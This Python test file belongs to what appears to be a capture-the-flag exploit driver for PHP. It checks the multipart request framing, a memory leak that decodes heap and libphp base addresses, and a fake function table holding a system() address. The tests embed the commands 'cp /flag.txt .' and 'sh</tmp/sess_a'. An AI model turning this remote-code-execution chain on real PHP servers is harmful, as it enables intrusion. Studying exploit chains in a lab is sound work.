#!/usr/bin/env python3
"""Local, network-free tests for the Chain D driver.

Run: python3 -I tests/test_framing.py
"""
import os
import struct
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, os.path.join(HERE, "..", "exploit"))

import chain_d_stock as E  # noqa: E402


def test_multipart_framing():
    b = b"BND"
    assert b"".join(E.part_blocks(("x", b"hello"), b)) == (
        b"--BND\r\n"
        b'Content-Disposition: form-data; name="x"\r\n'
        b"\r\n"
        b"hello\r\n"
    )
    assert b"".join(E.part_blocks(("f", b"A", "a.txt"), b)) == (
        b"--BND\r\n"
        b'Content-Disposition: form-data; name="f"; filename="a.txt"\r\n'
        b"Content-Type: application/octet-stream\r\n"
        b"\r\n"
        b"A\r\n"
    )
    assert b"".join(E.part_blocks(("big", b"Z", None, b"x:\n"), b)) == (
        b"--BND\r\n"
        b'Content-Disposition: form-data; name="big"\r\n'
        b"x:\n"
        b"\r\n"
        b"Z\r\n"
    )
    assert b"".join(E.body_blocks([("x", b"1")], b)) == (
        b"--BND\r\n"
        b'Content-Disposition: form-data; name="x"\r\n'
        b"\r\n"
        b"1\r\n"
        b"--BND--\r\n"
    )


def test_request_head_ordering():
    t = E.Target("http://127.0.0.1:8080/index.php", 10)
    head = E.request_head(t, b"B", False, False, content_length=5)
    assert head.startswith(b"POST /index.php HTTP/1.1\r\n")
    assert b"Content-Length: 5\r\n" in head
    assert b"Content-Length" in head.split(b"\r\n\r\n")[0]
    assert head.endswith(b"Connection: close\r\n\r\n")
    chunked = E.request_head(t, b"B", True, True)
    assert b"Transfer-Encoding: chunked\r\n" in chunked
    assert b"Connection: keep-alive\r\n" in chunked


def test_fake_table_layout():
    table_addr = 0x7F0000000000
    system_addr = 0x7F0001000000
    cmd = b"cp /flag.txt ."
    t = E.fake_table(table_addr, system_addr, cmd)
    assert len(t) == 167
    assert struct.unpack_from("<Q", t, 0x30)[0] == system_addr
    assert struct.unpack_from("<Q", t, 0x10)[0] == table_addr + 0x20
    assert struct.unpack_from("<Q", t, 0x70)[0] == table_addr + 0x80
    assert struct.unpack_from("<I", t, 0x78)[0] == 6
    assert struct.unpack_from("<Q", t, 0x90)[0] == len(cmd)
    assert t[0x98:0x98 + len(cmd)] == cmd
    assert t[0x98 + len(cmd)] == 0


def test_live_ref_layout():
    table_addr = 0x7F0000000000
    ref = E.live_ref(table_addr)
    assert len(ref) == E.LIVE_LEN
    assert struct.unpack_from("<II", ref, 0)[0] == 1
    assert struct.unpack_from("<II", ref, 0)[1] == 10
    assert struct.unpack_from("<Q", ref, 8)[0] == table_addr
    assert struct.unpack_from("<I", ref, 0x10)[0] == 0x307


def test_decode_bases():
    heap = 0x7F1234000000
    libphp = heap + 0x1C00000
    raw = bytearray()
    raw += struct.pack("<Q", heap + 0x100) * 12          # 2 MB-aligned cluster
    raw += struct.pack("<Q", libphp + E.ZVAL_PTR_DTOR) * 12
    raw += b"A" * 1024                                   # past the 1000B floor
    got_heap, got_module, count = E.decode_bases(bytes(raw))
    assert got_heap == heap, hex(got_heap)
    assert got_module == libphp, hex(got_module)
    assert count >= 12
    # below the 8-hit floor -> rejection (still above the length floor)
    short = struct.pack("<Q", heap) * 4 + b"A" * 1024
    assert E.decode_bases(short) == (0, 0, 0)


def test_command_limit():
    assert len("cp /flag.txt .") == 14
    assert len("sh</tmp/sess_a") == 14


if __name__ == "__main__":
    for name, fn in sorted(globals().items()):
        if name.startswith("test_"):
            fn()
            print("ok", name)
    print("all framing/layout tests passed")
